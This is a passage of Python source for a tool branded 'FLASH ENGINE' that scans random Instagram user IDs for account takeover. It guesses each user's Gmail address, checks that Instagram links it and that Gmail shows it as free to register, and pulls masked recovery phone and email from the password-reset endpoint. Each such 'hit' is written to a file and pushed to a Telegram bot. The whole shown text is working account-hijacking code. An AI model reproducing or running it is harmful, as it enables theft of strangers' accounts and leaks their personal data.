        """Call a Telegram Bot API method. Returns `result` on success, else None."""
        if not self.tg_token:
            return None
        url = f"{self._api_base}/bot{self.tg_token}/{method}"
        payload = dict(payload or {})
        with self._send_lock:
            for attempt in range(retries):
                try:
                    r = self._session.post(url, json=payload, timeout=20)
                    try:
                        data = r.json()
                    except Exception:
                        data = {}
                    if r.status_code == 200 and data.get("ok"):
                        return data.get("result")
                    if r.status_code == 429:
                        wait = int((data.get("parameters") or {}).get("retry_after", 3))
                        wait = max(1, min(wait, 60))
                        print(f"{Y}  [!] telegram flood wait {wait}s ({method}){R}", flush=True)
                        time.sleep(wait)
                        continue
                    print(f"{RED}  [!] telegram {method} HTTP {r.status_code}: {(r.text or '')[:160]}{R}", flush=True)
                    if 400 <= r.status_code < 500 and r.status_code != 420:
                        return None
                    time.sleep(2 * (attempt + 1))
                except Exception as e:
                    print(f"{RED}  [!] telegram {method} error: {str(e)[:100]}{R}", flush=True)
                    time.sleep(2 * (attempt + 1))
        print(f"{RED}  [!] telegram {method} failed after {retries} tries{R}", flush=True)
        return None

    def send_message(self, msg, pin=False, retries=5):
        """Send an HTML message. If pin=True, pin that exact message after sending."""
        result = self.api("sendMessage", {
            "chat_id": self.tg_chat,
            "text": msg,
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        }, retries=retries)
        if not isinstance(result, dict):
            return None
        message_id = result.get("message_id")
        if pin and message_id:
            ok = self.api("pinChatMessage", {
                "chat_id": self.tg_chat,
                "message_id": message_id,
                "disable_notification": True,
            })
            if not ok:
                print(f"{Y}  [!] hit sent but pin failed (message_id={message_id}){R}", flush=True)
        return message_id

    def format_good(self, username, email, data):
        full_name = data.get('full_name') or ''
        followers = data.get('follower_count') or 0
        posts = data.get('media_count') or 0
        return (
            f"✦ <b>FLASH GOOD</b> ✦\n"
            f"✦ <b>Name</b>  : <i>{html_escape(full_name or '-')}</i>\n"
            f"✦ <b>User</b>  : <i>@{html_escape(username)}</i>\n"
            f"✦ <b>Email</b> : <code>{html_escape(email)}</code>\n"
            f"✦ <b>Fol</b>   : <i>{followers:,}</i> | <b>Posts</b>: <i>{posts}</i>\n"
            f"✦ <a href='https://instagram.com/{html_escape(username)}'>Open IG Profile</a>"
        )

    def save_to_file(self, msg, filename=None):
        filename = filename or HITS_FILE
        with _file_lock:
            with open(filename, 'a', encoding='utf-8') as f:
                f.write(f'{msg}\n')

    def _get_monetization_status(self, data):
        followers = data.get('follower_count', 0)
        posts = data.get('media_count', 0)
        is_private = data.get('is_private', True)
        if followers >= 50 and posts >= 0 and not is_private:
            return "✅ Eligible"
        return "❌ Not Eligible"

    def _fetch_reset_contact(self, username):
        try:
            headers = {
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                "x-ig-app-id": "936619743392459",
                "x-requested-with": "XMLHttpRequest",
                "origin": "https://www.instagram.com",
                "referer": "https://www.instagram.com/accounts/password/reset/",
            }
            with httpx.Client(http2=True, headers=headers, timeout=10) as client:
                r = client.post(
                    "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                    data={"email_or_username": username}
                )
            if r.status_code == 200:
                data = r.json()
                if data.get("status") == "ok":
                    phone = (
                        data.get('sms_primary_masked_phone_number') or
                        data.get('phone_number') or
                        data.get('unmasked_phone_number')
                    )
                    mail_mask = data.get('obfuscated_email') or data.get('contact_point')
                    if phone and mail_mask:
                        return f"📞 {phone} | 📧 {mail_mask}"
                    if phone:
                        return f"📞 {phone}"
                    if mail_mask:
                        return f"📧 {mail_mask}"
            return "-"
        except Exception:
            return "-"

    def format_result(self, data):
        username = data.get('username', '')
        full_name = data.get('full_name', '')
        followers = data.get('follower_count') or 0
        following = data.get('following_count') or 0
        posts = data.get('media_count') or 0
        email = data.get('email', f"{username}@gmail.com")
        domain = email.split('@')[1] if '@' in email else 'gmail.com'
        bio = (data.get('biography') or '')[:50]
        pk = data.get('pk', 0)
        try:
            pk_int = int(pk)
            year_ranges = [
                (1, 5000000, 2010), (5000001, 17750000, 2011),
                (17750001, 279760000, 2012), (279760001, 900990000, 2013),
                (900990001, 1629010000, 2014), (1629010001, 2369359761, 2015),
                (2369359762, 4239516754, 2016), (4239516755, 6345108209, 2017),
                (6345108210, 10016232395, 2018), (10016232396, 27238602159, 2019),
                (27238602160, 43464475395, 2020), (43464475395, 50289297647, 2021),
                (50289297647, 57464707082, 2022), (57464707082, 63313426938, 2023),
                (63313426938, 70134323896, 2024), (70313426938, 78313496938, 2025),
            ]
            year = "2023+"
            for low, high, y in year_ranges:
                if low <= pk_int <= high:
                    year = str(y)
                    break
        except Exception:
            year = "Unknown"

        reset_mask = self._fetch_reset_contact(username)
        monetization = self._get_monetization_status(data)

        slip_rows = [
            ("✦ name", full_name or "-"),
            ("✦ user", f"@{username}"),
            ("✦ email", email),
            ("✦ domain", domain),
            ("✦ fol", f"{followers:,}"),
            ("✦ foll", f"{following:,}"),
            ("✦ posts", f"{posts}"),
            ("✦ year", year),
            ("✦ reset", reset_mask),
            ("✦ earn", monetization),
            ("✦ bio", bio if bio else "-"),
        ]

        console_lines = [
            f"{CYAN}╭─────────────────── ✦ F L A S H   H I T   S L I P ✦ ───────────────────╮{R}",
            f"{CYAN}│ {GOLD}✦ FLASH ENGINE  •  {PINK}✦ CLEAN GMAIL HIT ✦                     {CYAN}│{R}",
            f"{CYAN}├────────────────────────────────────────────────────────────┤{R}",
        ]
        for k, v in slip_rows:
            console_lines.append(
                f"{CYAN}│ {PINK}{k.ljust(11)} {GRAY}:{R} {W}{str(v)[:39].ljust(39)} {CYAN}│{R}"
            )
        console_lines.append(f"{CYAN}├────────────────────────────────────────────────────────────┤{R}")
        console_lines.append(
            f"{CYAN}│ {B}✦ https://instagram.com/{username[:31].ljust(31)} {CYAN}│{R}"
        )
        console_lines.append(
            f"{CYAN}│ {GOLD}✦ FLASH ENGINE  •  GMAIL AVAILABILITY CHECKER{' '.ljust(22)} {CYAN}│{R}"
        )
        console_lines.append(f"{CYAN}╰────────────────────── ✦ FLASH ENGINE ✦ ─────────────────────────╯{R}")
        console_msg = "\n".join(console_lines)

        telegram_msg = (
            f"✦ <b>FLASH HIT</b> ✦\n"
            f"✦ <b>Engine</b> : <i>FLASH</i>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"✦ <b>Name</b>  : <i>{html_escape(full_name or '-')}</i>\n"
            f"✦ <b>User</b>  : <i>@{html_escape(username)}</i>\n"
            f"✦ <b>Email</b> : <code>{html_escape(email)}</code>\n"
            f"✦ <b>Fol</b>   : <i>{followers:,}</i> | <b>Posts</b>: <i>{posts}</i>\n"
            f"✦ <b>Year</b>  : <i>{html_escape(str(year))}</i>\n"
            f"✦ <b>Reset</b> : <i>{html_escape(str(reset_mask))}</i>\n"
            f"✦ <b>Earn</b>  : <i>{html_escape(str(monetization))}</i>\n"
            f"✦ <b>Bio</b>   : <i>{html_escape(bio) if bio else '-'}</i>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>FLASH ENGINE</b>\n"
            f"✦ <a href='https://instagram.com/{html_escape(username)}'>Open IG Profile</a>"
        )

        return console_msg, telegram_msg

reporter = ReportManager()
reporter.setup()
google = GoogleEngine()
insta = InstagramEngine()


def start_command_poller():
    """Listen for Telegram /check commands and reply with live stats (authorized chat only)."""
    if not reporter.tg_token:
        return
    token = reporter.tg_token
    base = reporter._api_base
    allowed_chat = str(reporter.tg_chat)
    headers = {"User-Agent": "flash-worker/1.0"}

    def _run():
        try:
            requests.post(
                f"{base}/bot{token}/deleteWebhook",
                json={"drop_pending_updates": False},
                headers=headers,
                timeout=15,
            )
        except Exception:
            pass
        offset = None
        while True:
            try:
                params = {"timeout": 25, "allowed_updates": json.dumps(["message"])}
                if offset is not None:
                    params["offset"] = offset
                r = requests.get(
                    f"{base}/bot{token}/getUpdates",
                    params=params,
                    headers=headers,
                    timeout=40,
                )
                data = r.json()
                if not data.get("ok"):
                    time.sleep(3)
                    continue
                updates = data.get("result") or []
                if not updates:
                    time.sleep(0.3)
                    continue
                for upd in updates:
                    try:
                        offset = max(offset or 0, int(upd.get("update_id", 0)) + 1)
                    except Exception:
                        pass
                    msg = upd.get("message") or upd.get("edited_message") or {}
                    text = (msg.get("text") or "").strip()
                    if not text.startswith("/"):
                        continue
                    cmd = text.split()[0].split("@")[0].lower()
                    chat_id = str((msg.get("chat") or {}).get("id", ""))
                    if chat_id != allowed_chat:
                        continue
                    if cmd == "/check":
                        reporter.api("sendMessage", {
                            "chat_id": allowed_chat,
                            "text": build_stats_message(),
                            "parse_mode": "HTML",
                            "disable_web_page_preview": True,
                        })
            except Exception:
                time.sleep(3)

    threading.Thread(target=_run, daemon=True, name="tg-check-cmd").start()


def process_user():
    global hits, good, bad, checked, fetched, skipped
    while True:
        try:
            user_id = random.randint(2500000000, 21254029834)
            user_data = insta.get_user_data(user_id)
            if not user_data:
                time.sleep(random.uniform(0.05, 0.15))
                continue

            username = user_data.get('username')
            if not username:
                continue

            with _display_lock:
                fetched += 1

            followers = user_data.get('follower_count', 0)
            if followers < MIN_FOLLOWERS:
                with _display_lock:
                    skipped += 1
                time.sleep(random.uniform(0.02, 0.08))
                continue

            email = f"{username}@gmail.com"

            ig_email = insta.check_email(email)
            with _display_lock:
                checked += 1
                if ig_email:
                    good += 1
                else:
                    bad += 1
            display()

            if ig_email:
                if google.check_availability(email) == 'good':
                    with _display_lock:
                        hits += 1
                    display()

                    profile = {
                        'username': username,
                        'email': email,
                        'full_name': user_data.get('full_name', ''),
                        'follower_count': followers,
                        'following_count': user_data.get('following_count') or 0,
                        'media_count': user_data.get('media_count') or 0,
                        'is_private': user_data.get('is_private', False),
                        'biography': user_data.get('biography', ''),
                        'pk': user_data.get('pk', ''),
                    }
                    console_msg, telegram_msg = reporter.format_result(profile)
                    print('\n' + console_msg)

                    plain_msg = re.sub(r'<[^>]+>', '', telegram_msg)
                    reporter.save_to_file(plain_msg)
                    reporter.send_message(telegram_msg, pin=True)
                elif TG_SEND_GOOD:
                    reporter.send_message(reporter.format_good(username, email, user_data))

            time.sleep(random.uniform(0.05, 0.15))

        except Exception:
            time.sleep(random.uniform(0.1, 0.2))
            continue

if __name__ == "__main__":
    reporter.send_message(
        "✦ <b>FLASH ENGINE STARTED</b> ✦\n"
        f"✦ <b>Threads</b> : <i>{THREADS}</i>\n"
        "✦ Send <code>/check</code> for live stats.",
        retries=3,
    )
    start_command_poller()
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        for _ in range(THREADS):
            executor.submit(process_user)

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print('\n' + PURPLE + ' ✦ FLASH ENGINE ✦  ►' + R)
